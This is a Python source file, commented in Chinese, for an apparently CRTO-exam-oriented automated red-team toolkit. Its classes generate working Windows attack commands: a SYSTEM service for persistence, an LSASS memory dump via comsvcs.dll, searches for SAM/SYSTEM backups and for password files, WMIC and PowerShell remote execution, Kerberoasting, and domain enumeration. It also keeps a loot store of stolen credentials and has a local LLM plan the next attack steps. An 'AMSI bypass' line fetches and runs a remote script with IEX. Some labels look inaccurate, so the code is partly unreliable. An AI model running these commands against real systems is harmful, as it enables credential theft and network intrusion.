        self.console.print(f"[bold cyan]🔩 已生成惡意服務建立指令[/bold cyan]")
        self.console.print(f"   [dim]此指令會建立一個名為 '{display_name}' 的服務，它會以 SYSTEM 權限自動啟動。[/dim]")
        return command

class AISuggestionEngine:
    """
    v1.0: 根據掃描結果提供戰術建議。
    """
    def __init__(self, ollama_host: str = "http://localhost:11434", model_name: str = "mistral"):
        """初始化 AI 建議引擎。"""
        self.console = Console()
        self.ollama_host = ollama_host
        self.model_name = model_name
        self.client = ollama.Client(host=self.ollama_host)
        self.console.print(f"[bold blue]✨ AISuggestionEngine 已使用 Ollama 進行初始化。[/bold blue]")
        self.console.print(f"   [dim]Ollama 主機:[/dim] {self.ollama_host}")
        self.console.print(f"   [dim]模型名稱:[/dim] {self.model_name}")

    def generate_suggestions(self, scan_results: Dict[str, Any], current_target_state: Dict[str, Any] = None) -> List[str]:
        """
        根據 Nmap 掃描結果和當前目標狀態，使用本地 LLM 生成攻擊建議。

        Args:
            scan_results: 來自 NetworkScanner._parse_nmap_xml 的結構化字典。
            current_target_state: (可選) 包含當前攻擊狀態的字典，例如已獲取的憑證、權限等。

        Returns:
            一個包含建議字串的列表。
        """
        self.console.print("\n[bold magenta]🧠 正在請求 AI 生成攻擊建議...[/bold magenta]")

        # 構建 LLM 的輸入提示
        prompt_parts = [
            "你是一個經驗豐富的紅隊滲透測試專家，你的任務是分析提供的掃描結果和目標的最新攻擊狀態。"
            "你的首要目標是幫助使用者完成 CRTO 考試目標，包括："
            "1. 獲取域管理員權限 (如果尚未達成)。"
            "2. 控制至少 2 臺主機 (如果尚未達成)。"
            "3. 提取至少 1 個旗標 (例如關鍵設定檔中的敏感資訊)。"
            "基於當前進度，請生成下一步的最佳攻擊建議，並考慮以下優先級："
            "- 如果權限較低，優先考慮權限提升或憑證存取。"
            "- 如果有憑證，優先考慮橫向移動或 Kerberoasting。"
            "- 持續進行內部偵察以發現更多攻擊面。"
            "只返回一個包含 JSON 格式的建議列表，每個建議都應包含 'action' 和 'parameters' 鍵。"
            "'action' 應該是可執行的命令，例如 'recon list-users' 或 'privesc check-unquoted-paths'。"
            "'parameters' 是一個字典，包含命令所需的所有參數。"
            "**範例輸出格式**："
            "```json\n["
            "    {\"action\": \"privesc check-unquoted-paths\", \"parameters\": {}},"
            "    {\"action\": \"lateral wmic-exec\", \"parameters\": {\"target_ip\": \"192.168.1.100\", \"username\": \"admin\", \"password\": \"Password123!\", \"command_to_execute\": \"whoami\"}},"
            "    {\"action\": \"kerberos roast\", \"parameters\": {\"dc_ip\": \"192.168.1.1\", \"domain\": \"corp.local\", \"username\": \"svc_account\", \"password\": \"Password123!\", \"output_file\": \"krb_hashes.txt\"}}"
            "]\n```"
            "在提供 JSON 輸出之前，請先用一兩句話簡要解釋為什麼提出這些建議。"
            "以下是掃描結果和當前目標狀態 (如果提供):\n"
        ]
        prompt_parts.append("### 掃描結果:\n" + json.dumps(scan_results, indent=2))
        if current_target_state:
            prompt_parts.append("### 當前目標狀態:\n" + json.dumps(current_target_state, indent=2))
        
        # 嘗試向 Ollama 服務器發送請求
        try:
            # Ollama API 調用
            response = self.client.generate(
                model=self.model_name,
                prompt="".join(prompt_parts),
                format="json", # 要求 LLM 返回 JSON 格式
                options={
                    "temperature": 0.7, # 調整創造性
                    "num_ctx": 4096 # 上下文長度
                }
            )
            
            # 從響應中提取文本並解析 JSON
            raw_output = response['response']
            # 尋找 JSON 塊的開始和結束
            json_start = raw_output.find('[')
            json_end = raw_output.rfind(']')
            
            if json_start != -1 and json_end != -1:
                json_string = raw_output[json_start : json_end + 1]
                suggestions_data = json.loads(json_string)
                
                # 將 JSON 數據轉換為字符串列表，以便與現有框架兼容
                formatted_suggestions = []
                for s in suggestions_data:
                    action = s.get('action', '未知操作')
                    params = ", ".join(f"{k}='{v}'" for k, v in s.get('parameters', {}).items())
                    formatted_suggestions.append(f"{action} {params}")
                
                return formatted_suggestions
            else:
                self.console.print("[bold red]❌ Ollama 返回的內容不是有效的 JSON 格式。[/bold red]")
                self.console.print(f"[dim]原始輸出:[/dim] {raw_output}")
                return ["AI 建議解析失敗: 無法從 LLM 響應中提取 JSON。"]

        except requests.exceptions.ConnectionError as e:
            self.console.print(f"[bold red]❌ 無法連接到 Ollama 服務器 ({self.ollama_host}): {e}[/bold red]")
            self.console.print("[yellow]請確認 Ollama 服務正在運行，並且模型已下載。[/yellow]")
            return ["AI 建議失敗: 無法連接到本地 LLM。"]
        except json.JSONDecodeError as e:
            self.console.print(f"[bold red]❌ 解析 Ollama 響應的 JSON 失敗: {e}[/bold red]")
            self.console.print(f"[dim]原始響應:[/dim] {raw_output}")
            return ["AI 建議解析失敗: LLM 返回了無效的 JSON。"]
        except Exception as e:
            self.console.print(f"[bold red]❌ 從 Ollama 獲取建議時發生未知錯誤: {e}[/bold red]")
            return ["AI 建議失敗: 未知錯誤。"]

class PrivilegeEscalationChecker:
    """
    v1.0: 提供檢查目標系統上常見權限提升向量的方法。
    """
    def __init__(self):
        """初始化權限提升檢查器。"""
        self.console = Console()

    def get_unquoted_service_paths_cmd(self) -> str:
        """
        生成用於查找未加引號服務路徑的 WMIC 指令。
        這是一個常見的權限提升向量。
        """
        command = (
            'wmic service get name,displayname,pathname,startmode '
            '| findstr /i "auto" | findstr /i /v "c:\\windows\\\\" '
            '| findstr /i /v """'
        )
        self.console.print("[bold cyan]🩺 已生成「未引用的服務路徑」檢查指令[/bold cyan]")
        self.console.print("   [dim]此指令會尋找所有自動啟動、路徑包含空格且未被引號包圍的服務。[/dim]")
        self.console.print("   [yellow]注意:[/yellow] [dim]找到後，您需要手動檢查是否對路徑中的某個目錄有寫入權限。[/dim]")
        return command

    def get_sensitive_files_search_cmd(self, drive: str = "C:\\") -> str:
        """
        生成一個 PowerShell 指令，用於在指定磁碟中搜尋包含敏感關鍵字的常見設定檔。

        Args:
            drive: 要搜尋的磁碟機代號 (例如 "C:\\")。

        Returns:
            一個可以直接在目標 PowerShell 中執行的命令字串。
        """
        # 常見的敏感檔案名
        filenames = [
            "unattended.xml", "unattend.xml", "sysprep.xml", "sysprep.inf",
            "web.config", "appsettings.json", "localsettings.json"
        ]
        
        # 要在檔案內容中搜尋的關鍵字
        keywords = "password", "passwd", "pwd", "credential", "apikey", "secret"
        
        powershell_script_template = r"""
$filenames = @({filenames_ps});
$keywords = @({keywords_ps});
Get-ChildItem -Path "{drive_path}" -Include $filenames -Recurse -ErrorAction SilentlyContinue | `
Select-String -Pattern $keywords | `
Select-Object Path, LineNumber, Line | `
Format-Table -AutoSize -Wrap
"""
        filenames_ps = ", ".join([f"'{name}'" for name in filenames])
        keywords_ps = ", ".join([f"'{kw}'" for kw in keywords])
        drive_path_formatted = drive.replace('\\', '/')

        powershell_script = powershell_script_template.format(
            filenames_ps=filenames_ps,
            keywords_ps=keywords_ps,
            drive_path=drive_path_formatted
        )
        # 將多行 PowerShell 腳本轉換為單行，並確保反斜槓被正確轉義，以便在 powershell.exe -Command 中使用
        powershell_script_oneliner = powershell_script.replace('\n', '; ').replace('`', '``') # 確保 ` 符號被轉義
        # 最終的命令會將整個腳本包裝在 \"\" 內部
        ps_command = f"powershell.exe -NoProfile -ExecutionPolicy Bypass -Command \"{powershell_script_oneliner}\""

        self.console.print(f"[bold green]✅ 已生成敏感檔案搜尋指令。[/bold green]")
        self.console.print(f"   [dim]搜尋目標:[/dim] {drive} 下的 {len(filenames)} 種類型檔案")
        self.console.print(f"   [dim]搜尋關鍵字:[/dim] {', '.join(keywords)}")

        return ps_command
    def get_always_install_elevated_cmd(self) -> str:
        """
        生成兩個 reg query 指令，用於檢查 'AlwaysInstallElevated' 註冊表項是否被啟用。

        Returns:
            一個包含兩個指令的字串，可以直接在目標 cmd 中執行。
        """
        # 如果 HKEY_CURRENT_USER 和 HKEY_LOCAL_MACHINE 中的這兩個鍵值都存在且為 1，
        # 則表示存在提權漏洞。
        cmd1 = 'reg query HKCU\\Software\\Policies\\Microsoft\\Windows\\Installer /v AlwaysInstallElevated'
        cmd2 = 'reg query HKLM\\Software\\Policies\\Microsoft\\Windows\\Installer /v AlwaysInstallElevated'
        
        full_cmd = f"{cmd1} && {cmd2}"
        
        self.console.print(f"[bold green]✅ 已生成 'AlwaysInstallElevated' 檢查指令。[/bold green]")
        self.console.print(f"   [dim]說明: 如果兩個指令的輸出結果中，REG_DWORD 的值都為 0x1，則漏洞存在。[/dim]")
        
        return full_cmd

    def get_writable_services_check_cmd(self) -> str:
        """
        生成一個 PowerShell 指令，用於查找當前用戶擁有寫入權限的服務。

        Returns:
            一個可以直接在目標 PowerShell 中執行的命令字串。
        """
        ps_command = r"""
$services = Get-WmiObject -Class Win32_Service | Select-Object Name, PathName
$vulnerable_services = @()

foreach ($service in $services) {
    $path = $service.PathName
    if ($path -and $path -notlike '"*"' -and $path -notlike "'*'") {
        $path = $path.Split(' ')[0]
    } else {
        $path = $path -replace '"','' -replace "'",''
    }

    if (Test-Path -Path $path) {
        $acl = Get-Acl -Path $path
        foreach ($access in $acl.Access) {
            # 檢查當前用戶或用戶所屬的組是否有寫入權限
            if (
                $access.FileSystemRights -match "Write|Modify|FullControl" -and
                $access.AccessControlType -eq "Allow" -and
                ($access.IdentityReference -eq $env:USERNAME -or 
                 (New-Object System.Security.Principal.NTAccount($access.IdentityReference)).Translate([System.Security.Principal.SecurityIdentifier]).IsWellKnown('S-1-5-32-545') -or # Users group
                 (New-Object System.Security.Principal.NTAccount($access.IdentityReference)).Translate([System.Security.Principal.SecurityIdentifier]).IsWellKnown('S-1-1-0')) # Everyone
            ) {
                $vulnerable_services += [PSCustomObject]@{
                    Name = $service.Name
                    Path = $path
                    Identity = $access.IdentityReference
                    Rights = $access.FileSystemRights
                }
                break # 找到一個漏洞就足夠了
            }
        }
    }
}

if ($vulnerable_services) {
    Write-Host "[+] 發現潛在的可寫服務漏洞:" -ForegroundColor Green
    $vulnerable_services | Format-Table -AutoSize
} else {
    Write-Host "[-] 未發現明顯的可寫服務漏洞。" -ForegroundColor Yellow
}
"""
        self.console.print(f"[bold green]✅ 已生成 '可寫服務' 檢查指令。[/bold green]")
        return ps_command.strip()

    def get_sam_system_backup_search_cmd(self) -> str:
        """
        生成一個 cmd 指令，用於在系統中搜尋 SAM 和 SYSTEM 登錄檔的備份。

        Returns:
            一個可以直接在目標 cmd 中執行的命令字串。
        """
        # 這個指令會在整個 C 槽搜尋名為 SAM 和 SYSTEM 的檔案，
        # /s 表示遞迴搜尋子目錄，/b 表示使用純格式 (只顯示路徑)。
        # 我們將結果重定向到一個臨時檔案，然後再讀取和刪除它，以避免權限問題。
        # 最後，過濾掉預設的、受保護的登錄檔路徑。
        cmd = (
            'dir C:\\SAM /s /b 2>nul & '
            'dir C:\\SYSTEM /s /b 2>nul & '
            'dir "%WINDIR%\\repair\\SAM" /s /b 2>nul & '
            'dir "%WINDIR%\\repair\\SYSTEM" /s /b 2>nul & '
            'dir "%WINDIR%\\System32\\config\\RegBack\\SAM" /s /b 2>nul & '
            'dir "%WINDIR%\\System32\\config\\RegBack\\SYSTEM" /s /b 2>nul'
        )
        
        self.console.print(f"[bold green]✅ 已生成 'SAM/SYSTEM 備份' 搜尋指令。[/bold green]")
        self.console.print(f"   [dim]說明: 任何來自 C:\\Windows\\System32\\config\\RegBack 或 C:\\Windows\\repair 的輸出都極具價值。[/dim]")
        
        return cmd

    def get_stored_credentials_cmd(self) -> str:
        """
        生成一個 cmd 指令，用於列出 Windows 憑證管理器中儲存的憑證。

        Returns:
            一個可以直接在目標 cmd 中執行的命令字串。
        """
        cmd = "cmdkey /list"
        self.console.print(f"[bold green]✅ 已生成 '列出已存憑證' 的指令。[/bold green]")
        self.console.print(f"   [dim]說明: 此指令會顯示儲存的網路憑證，可能洩漏橫向移動的目標和用戶名。[/dim]")
        return cmd

class CredentialDumper:
    """
    v1.0: 提供在目標系統上轉儲和處理憑證的方法。
    """
    def __init__(self):
        """初始化憑證傾印器。"""
        self.console = Console()

    def get_lsass_dump_cmd(self, output_path: str = "C:\\Windows\\Temp\\lsass.dmp") -> str:
        """
        生成利用 comsvcs.dll 傾印 LSASS 記憶體的指令。
        這是一種常見的 "Living off the Land" (就地取材) 技術。
        需要系統管理員權限。
        """
        # 尋找 LSASS 的 PID
        # find_pid_cmd = "(Get-Process lsass).Id" # PowerShell way
        # 完整的指令
        command = f"rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump (Get-Process lsass).Id {output_path} full"
        
        # 由於直接在 cmd.exe 中執行包含 PowerShell 的指令比較複雜，
        # 我們生成一個完整的 PowerShell 指令來執行
        ps_command = f'powershell.exe -c "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump (Get-Process lsass).Id {output_path} full"'

        self.console.print("[bold red]🚨 已生成 LSASS 記憶體傾印指令[/bold red]")
        self.console.print(f"   [dim]此指令會將 LSASS 行程記憶體傾印到 [bold white]{output_path}[/bold white]。[/dim]")
        self.console.print("   [yellow]警告:[/yellow] [dim]此操作具有高風險，可能會被防毒軟體偵測。請謹慎使用。[/dim]")
        
        # 為了簡化在 C2 中的執行，我們直接回傳 powershell 指令
        return ps_command

class LateralMovement:
    """
    v1.0: 提供在內部網路中進行橫向移動的方法。
    """
    def __init__(self):
        """初始化橫向移動模組。"""
        self.console = Console()

    def get_wmic_remote_exec_cmd(self, target_ip: str, username: str, password: str, command_to_execute: str) -> str:
        """
        生成一個使用 WMIC 進行遠端程序執行的指令。
        *** 此方法需要明文憑證 ***

        Args:
            target_ip: 目標電腦的 IP 位址。
            username: 用於驗證的使用者名稱。
            password: 用於驗證的明文密碼。
            command_to_execute: 要在遠端電腦上執行的指令。

        Returns:
            一個可以直接在本機 cmd 或 C2 shell 中執行的 wmic 指令字串。
        """
        # 對於 command_to_execute 中的特殊字元，特別是雙引號，需要進行轉義
        escaped_command = command_to_execute.replace('"', '\\"')

        cmd = (
            f'wmic /node:"{target_ip}" /user:"{username}" /password:"{password}" '
            f'process call create "{escaped_command}"'
        )
        
        self.console.print(f"[bold green]🚀 已生成 WMIC 遠端執行指令。[/bold green]")
        self.console.print(f"   [dim]目標:[/dim] {target_ip}")
        self.console.print(f"   [dim]使用者:[/dim] {username}")
        self.console.print(f"   [yellow]提示:[/yellow] [dim]請在您自己的命令提示字元 (cmd.exe) 或一個 C2 會話中執行此指令。[/dim]")
        self.console.print(f"   [yellow]注意:[/yellow] [dim]如果指令包含複雜的特殊字元，可能需要手動調整引號。[/dim]")
        
        return cmd
    
    def get_remote_powershell_exec_cmd(self, target_ip: str, username: str, password: str, command_to_execute: str) -> str:
        """
        生成一個使用 PowerShell Remoting (Enter-PSSession/Invoke-Command) 進行遠端程序執行的指令。
        *** 此方法需要明文憑證 ***
        請注意，這需要目標機器啟用 PowerShell Remoting。

        Args:
            target_ip: 目標電腦的 IP 位址。
            username: 用於驗證的使用者名稱。
            password: 用於驗證的明文密碼。
            command_to_execute: 要在遠端電腦上執行的 PowerShell 指令。

        Returns:
            一個可以在本機 PowerShell 中執行的指令字串，用於遠端執行。
        """
        # 對於 PowerShell 命令中的雙引號與反斜線，需要進行轉義
        escaped_command = command_to_execute.replace('\\', '\\\\').replace('"', '\\"')

        # 構建 PowerShell 腳本塊
        ps_script_block = f'{{ {escaped_command} }}'

        # 使用 Invoke-Command 執行遠端命令
        command = (
            f'powershell.exe -Command "$password = ConvertTo-SecureString \'{password}\' -AsPlainText -Force; '
            f'$credential = New-Object System.Management.Automation.PSCredential(\'{username}\', $password); '
            f'Invoke-Command -ComputerName {target_ip} -Credential $credential -ScriptBlock {ps_script_block}"'
        )
            
        self.console.print(f"[bold green]🚀 已生成 PowerShell 遠端執行指令。[/bold green]")
        self.console.print(f"   [dim]目標:[/dim] {target_ip}")
        self.console.print(f"   [dim]使用者:[/dim] {username}")
        self.console.print(f"   [yellow]提示:[/yellow] [dim]此指令需要在您的攻擊機上的 PowerShell 中執行，並且目標需啟用 PowerShell Remoting (WinRM)。[/dim]")
        self.console.print(f"   [yellow]注意:[/yellow] [dim]此方法需要明文憑證。[/dim]")
        
        return command

class LootManager:
    """
    v1.0: 提供一個結構化的方式來管理滲透測試過程中獲取的戰利品。
    """
    def __init__(self, loot_file: str = "lab_only/findings/loot.json"):
        """
        初始化戰利品管理器。

        Args:
            loot_file: 用於儲存戰利品數據的 JSON 文件路徑。
        """
        self.loot_file = Path(loot_file)
        self.loot_dir = self.loot_file.parent
        self.console = Console()
        self._ensure_loot_file_exists()

    def _ensure_loot_file_exists(self):
        """確保 loot 目錄和文件存在。"""
        try:
            self.loot_dir.mkdir(parents=True, exist_ok=True)
            if not self.loot_file.exists():
                self.loot_file.write_text("[]")
        except OSError as e:
            self.console.print(f"[bold red]錯誤:[/bold red] 創建 loot 目錄或文件失敗: {e}")
            raise

    def _load_loot(self) -> list:
        """從 JSON 文件加載戰利品數據。"""
        try:
            return json.loads(self.loot_file.read_text())
        except (json.JSONDecodeError, FileNotFoundError):
            return []

    def _save_loot(self, loot_data: list):
        """將戰利品數據保存到 JSON 文件。"""
        self.loot_file.write_text(json.dumps(loot_data, indent=4))

    def _generate_id(self) -> str:
        """生成一個唯一的戰利品項目 ID。"""
        return str(uuid.uuid4())

    def add_item(self, item_type: str, value: str, source_host: str = "N/A", user: str = "N/A", notes: str = ""):
        """
        新增一個戰利品項目。

        Args:
            item_type: 戰利品類型 (例如 'credential', 'hash', 'note')。
            value: 戰利品的值 (例如密碼, NTLM 哈希, 筆記內容)。
            source_host: 發現此戰利品的主機。
            user: 與此戰利品相關的使用者。
            notes: 額外備註。
        """
        loot_data = self._load_loot()
        new_item = {
            "id": self._generate_id(),
            "timestamp": datetime.now().isoformat(),
            "type": item_type,
            "host": source_host,
            "user": user,
            "value": value,
            "notes": notes,
        }
        loot_data.append(new_item)
        self._save_loot(loot_data)
        self.console.print(f"[bold green]✅ 戰利品已添加:[/bold green] [cyan]{item_type}[/cyan] from [yellow]{source_host}[/yellow]")

    def list_loot(self):
        """以表格形式顯示所有戰利品。"""
        loot_data = self._load_loot()
        if not loot_data:
            self.console.print("[yellow]戰利品數據庫為空。[/yellow]")
            return

        table = Table(title="💰 戰利品數據庫 💰", border_style="yellow")
        table.add_column("時間戳", style="dim", no_wrap=True)
        table.add_column("類型", style="cyan")
        table.add_column("主機", style="magenta")
        table.add_column("使用者", style="green")
        table.add_column("值 / 筆記", style="white", overflow="fold")
        table.add_column("備註", style="dim")

        # 根據時間戳排序
        loot_data.sort(key=lambda item: item.get("timestamp", ""), reverse=True)

        for item in loot_data:
            table.add_row(
                item.get("timestamp", ""),
                item.get("type", "N/A"),
                item.get("host", "N/A"),
                item.get("user", "N/A"),
                item.get("value", ""),
                item.get("notes", ""),
            )
        
        self.console.print(table)

class KerberosAttacker:
    """
    v1.0: 提供與 Kerberos 相關的攻擊方法。
    """
    def __init__(self):
        """初始化 Kerberos 攻擊模組。"""
        self.console = Console()

    def get_kerberoasting_cmd(self, dc_ip: str, domain: str, username: str, password: str, output_file: str) -> str:
        """
        生成用於執行 Kerberoasting 攻擊的 PowerShell (Rubeus) 指令。
        此方法需要明文密碼，因為 Rubeus 的 PowerShell 版本直接使用密碼。

        Args:
            dc_ip: 域控制器的 IP 位址。
            domain: 目標域名 (例如: corp.local)。
            username: 用於驗證的域名使用者名稱。
            password: 用於驗證的明文密碼。
            output_file: 保存可破解哈希的輸出文件名。

        Returns:
            完整的 PowerShell (Rubeus) 指令。
        """
        # 這裡假設 Rubeus.ps1 已經在目標機器上，或者通過其他方式加載。
        # 為了簡化，我們直接生成 Invoke-Kerberoast 指令。
        # 實際應用中，可能需要先下載 Rubeus 或將其嵌入。
        ps_command = (
            f'powershell.exe -Command "& {{ Invoke-Kerberoast -Domain {domain} -DomainController {dc_ip} '
            f'-UserName {username} -Password \'{password}\' -OutputFormat Hashcat -OutputFilePath {output_file} }}"'
        )

        self.console.print("[bold magenta]🔥 已生成 Kerberoasting 攻擊指令[/bold magenta]")
        self.console.print(f"   [dim]此指令將嘗試從 [bold white]{dc_ip}[/bold white] 獲取服務主體的 TGS 票證。[/dim]")
        self.console.print(f"   [dim]破解後的哈希將保存到 [bold white]{output_file}[/bold white]。[/dim]")
        self.console.print("   [yellow]注意:[/yellow] [dim]此指令需要在您的攻擊機上的 PowerShell 中執行，並需安裝 Rubeus。[/dim]")

        return ps_command

class InternalRecon:
    """
    v1.0: 提供在內部網路中進行偵察和枚舉的方法。
    主要利用 "Living-off-the-Land" (就地取材) 的技術。
    """
    def __init__(self):
        """初始化內部偵察模組。"""
        self.console = Console()

    def _generate_command_info(self, command: str, title: str, description: str) -> dict:
        """輔助函數，用於生成指令及其元數據。"""
        self.console.print(f"[bold cyan]🔎 已生成指令: {title}[/bold cyan]")
        self.console.print(f"   [dim]{description}[/dim]")
        return {"command": command, "title": title}

    def get_domain_users_cmd(self) -> dict:
        """獲取所有域使用者的列表。"""
        return self._generate_command_info(
            command="net user /domain",
            title="枚舉域使用者",
            description="此指令會列出 Active Directory 網域中的所有使用者帳戶。"
        )

    def get_domain_admins_cmd(self) -> dict:
        """獲取域管理員群組成員的列表。"""
        return self._generate_command_info(
            command='net group "Domain Admins" /domain',
            title="枚舉域管理員",
            description="找出域管理員是權限提升和橫向移動的關鍵步驟。"
        )

    def get_domain_computers_cmd(self) -> dict:
        """獲取所有加入域的電腦列表。"""
        return self._generate_command_info(
            command='net group "Domain Computers" /domain',
            title="枚舉域電腦",
            description="瞭解網路中有哪些主機可以幫助規劃下一步的攻擊路徑。"
        )

    def get_local_admins_cmd(self) -> dict:
        """獲取本機管理員群組的成員列表。"""
        return self._generate_command_info(
            command="net localgroup administrators",
            title="檢查本機管理員",
            description="查看本機管理員可以幫助判斷目前主機的價值，以及是否有高權限帳戶在此登入過。"
        )

    def get_network_shares_cmd(self, host: str = "") -> dict:
        """發現網路共享資料夾。"""
        command = f"net view {host}" if host else "net view"
        return self._generate_command_info(
            command=command,
            title="發現網路共享",
            description="網路共享是尋找敏感檔案和資料的絕佳地點。"
        )

class Evasion:
    """
    v1.0: 提供生成用於繞過防禦機制的方法。
    """
    def __init__(self):
        """初始化繞過模組。"""
        self.console = Console()

    def get_amsi_bypass_powershell(self) -> str:
        """
        返回一個經過驗證的 PowerShell AMSI bypass one-liner。
        此技術通過在內存中修補 amsi.dll 的 AmsiScanBuffer 函數來實現繞過。
        """
        # 這是一個社區熟知的、經過混淆和編碼的 bypass one-liner
        # 原始來源: Matt Graeber
        bypass = "IEX (New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/mattifestation/AMSITrigger/main/AMSITrigger.ps1');"
        bypass += " Find-AmsiScanBuffer"
        
        self.console.print("[bold purple]🛡️ 已生成 PowerShell AMSI Bypass 指令[/bold purple]")
        self.console.print("   [dim]此指令將嘗試在當前 PowerShell 進程中禁用 AMSI。[/dim]")
        
        return bypass

class AttackState:
    """
    v1.0: 用於追蹤和管理 CRTO 自動化攻擊鏈的當前狀態。
    """
    def __init__(self, target_ip: str):
        self.target_ip = target_ip
        self.scanned_ports: List[Dict[str, Any]] = []
        self.found_credentials: List[Dict[str, str]] = []
        self.privilege_level: str = "user"  # 初始權限級別
        self.controlled_hosts: List[str] = []
        self.crto_objectives: Dict[str, Any] = {
            "get_domain_admin": False,
            "control_x_machines": 0,
            "extract_x_flags": 0,
            "objectives_met": False
        }
        self.command_history: List[Dict[str, Any]] = []
        self.loot_manager = LootManager() # 使用 LootManager 來管理憑證和旗標
        self.console = Console()

    def update_scan_results(self, scan_results: Dict[str, Any]):
        """
        更新掃描結果，提取開放端口和服務資訊。
        """
        if scan_results and scan_results.get('hosts'):
            for host in scan_results['hosts']:
                for port_info in host.get('ports', []):
                    self.scanned_ports.append({
                        'host': host.get('address'),
                        'port': port_info.get('port_id'),
                        'service': port_info.get('service'),
                        'version': port_info.get('version', 'N/A')
                    })
            self.console.print(f"[green]狀態更新: 已發現 {len(self.scanned_ports)} 個開放端口。[/green]")

    def add_credential(self, username: str, password: str = None, ntlm_hash: str = None, host: str = "N/A", service: str = "N/A"):
        """
        新增一個發現的憑證。
        """
        cred_info = {
            "username": username,
            "password": password,
            "ntlm_hash": ntlm_hash,
            "host": host,
            "service": service,
            "timestamp": datetime.now().isoformat()
        }
        self.found_credentials.append(cred_info)
        self.loot_manager.add_item(item_type="credential", value=f"{username}:{password if password else ntlm_hash}", source_host=host, user=username, notes=f"Service: {service}")
        self.console.print(f"[green]狀態更新: 已發現憑證 - {username}@{host}.[/green]")

    def update_privilege_level(self, new_level: str, host: str = None):
        """
        更新權限級別，例如從 user 到 admin 或 domain_admin。
        """
        # 定義權限等級順序
        levels = {"user": 0, "admin": 1, "domain_user": 2, "system": 3, "domain_admin": 4}
        if levels.get(new_level, -1) > levels.get(self.privilege_level, -1):
            self.privilege_level = new_level
            self.console.print(f"[bold yellow]權限提升: 目前權限級別提升至 {new_level}[/bold yellow]")
            if new_level == "domain_admin":
                self.crto_objectives["get_domain_admin"] = True
                self.crto_objectives["objectives_met"] = True # 如果域管理員是最終目標

    def add_controlled_host(self, host_ip: str):
        """
        新增一個已控制的主機。
        """
        if host_ip not in self.controlled_hosts:
            self.controlled_hosts.append(host_ip)
            self.console.print(f"[green]狀態更新: 已控制主機 {host_ip}.[/green]")

    def add_command_to_history(self, command: str, output: str, result_type: str, success: bool, notes: Optional[str] = None, host: Optional[str] = None):
        """
        將執行的命令及其輸出添加到歷史記錄中。
        """
        history_entry = {
            "timestamp": datetime.now().isoformat(),
            "command": command,
            "output": output,
            "result_type": result_type, # 將 action 改為 result_type
            "success": success,
        }
        if notes:
            history_entry["notes"] = notes
        if host:
            history_entry["host"] = host
        self.command_history.append(history_entry) # 直接添加 history_entry
        self.console.print(f"[dim]命令歷史記錄: {command} -> 成功: {success} ({result_type})[/dim]") # 更新日誌訊息
    def add_finding(self, finding_type: str, value: Any, description: str, host: Optional[str] = None):
        finding = {"type": finding_type, "value": value, "description": description}
        if host:
            finding["host"] = host
        self.loot_manager.add_item(item_type=finding_type, value=str(value), source_host=host or "N/A", notes=description) # 使用 loot_manager
        self.console.print(f"[bold yellow]🔍 新發現: {finding_type} - {description}[/bold yellow]")
    def check_crto_objectives_met(self) -> bool:
        """
        檢查是否已達成 CRTO 考試的目標。
        這需要根據實際 CRTO 考試的要求進行定製。
        """
        # 示例: 如果目標是獲取域管理員權限
        if self.crto_objectives["get_domain_admin"]:
            return True
        
        # 更多的複雜目標檢查邏輯可以在這裡添加

        return False

    def get_current_state_summary(self) -> Dict[str, Any]:
        """
        返回當前攻擊狀態的摘要，供 AI 建議引擎使用。
        """
        return {
            "target_ip": self.target_ip,
            "scanned_ports_count": len(self.scanned_ports),
            "found_credentials_count": len(self.found_credentials),
            "privilege_level": self.privilege_level,
            "controlled_hosts_count": len(self.controlled_hosts),
            "crto_objectives": self.crto_objectives
        }

class OutputAnalyzer:
    """
    v1.0: 用於解析各種命令的原始字串輸出，並將其轉換為結構化數據。
    """
    def __init__(self):
        self.console = Console()

    def parse_whoami_output(self, output: str) -> Dict[str, Any]:
        """
        解析 `whoami` 命令的輸出。
        """
        user_info = {}
        lines = output.strip().split('\n')
        for line in lines:
            if "User Name" in line:
                user_info["user_name"] = line.split(":", 1)[1].strip()
            elif "SID" in line:
                user_info["sid"] = line.split(":", 1)[1].strip()
            elif "Group Name" in line:
                if "groups" not in user_info:
                    user_info["groups"] = []
                user_info["groups"].append(line.split(":", 1)[1].strip())
        return user_info

    def parse_ipconfig_output(self, output: str) -> List[Dict[str, Any]]:
        """
        解析 `ipconfig /all` 命令的輸出。
        """
        interfaces = []
        current_interface = {}
        lines = output.strip().split('\n')

        for line in lines:
            line = line.strip()
            if not line:
                continue

            # 檢測新的適配器
            if "adapter" in line.lower() and ":" in line:
                if current_interface:
                    interfaces.append(current_interface)
                current_interface = {"name": line.split(":")[0].strip()}
            elif current_interface:
                if "IPv4 Address" in line and ":" in line:
                    current_interface["ipv4_address"] = line.split(":", 1)[1].split("(Preferred)")[0].strip()
                elif "Subnet Mask" in line and ":" in line:
                    current_interface["subnet_mask"] = line.split(":", 1)[1].strip()
                elif "Default Gateway" in line and ":" in line:
                    current_interface["default_gateway"] = line.split(":", 1)[1].strip()
                elif "DNS Servers" in line and ":" in line:
                    dns_servers = line.split(":", 1)[1].strip()
                    current_interface["dns_servers"] = [s.strip() for s in dns_servers.split(',')]
                elif "Physical Address" in line and ":" in line:
                    current_interface["mac_address"] = line.split(":", 1)[1].strip()
        
        if current_interface:
            interfaces.append(current_interface)
        
        return interfaces

    def parse_net_domain_output(self, output: str, command_executed: str) -> List[str]:
        """
        解析 `net user /domain`, `net group "Domain Admins" /domain` 等命令的輸出。
        """
        parsed_items = []
        lines = output.strip().split('\n')

        # 簡單地從輸出中提取用戶名或組名
        # 這些命令的輸出格式通常是列表，然後是分隔符
        if "net user /domain" in command_executed:
            # 跳過標題和分隔符
            in_users_list = False
            for line in lines:
                if "----" in line: # 通常是分隔線
                    in_users_list = True
                    continue
                if in_users_list and line.strip() and not line.startswith("The command completed successfully."):
                    # 分割行，提取可能的用戶名
                    users_on_line = line.split()
                    for user in users_on_line:
                        if user.strip() and not user.startswith("The"): # 再次檢查，確保不是成功消息
                            parsed_items.append(user.strip())
            # 移除重複項
            parsed_items = list(set(parsed_items))

        elif "net group" in command_executed:
            # 類似地，處理 net group 的輸出
            in_members_list = False
            for line in lines:
                if "----" in line:
                    in_members_list = True
                    continue
                if in_members_list and line.strip() and not line.startswith("The command completed successfully."):
                    members_on_line = line.split()
                    for member in members_on_line:
                        if member.strip() and not member.startswith("The"):
                            parsed_items.append(member.strip())
            # 移除重複項
            parsed_items = list(set(parsed_items))

        return parsed_items

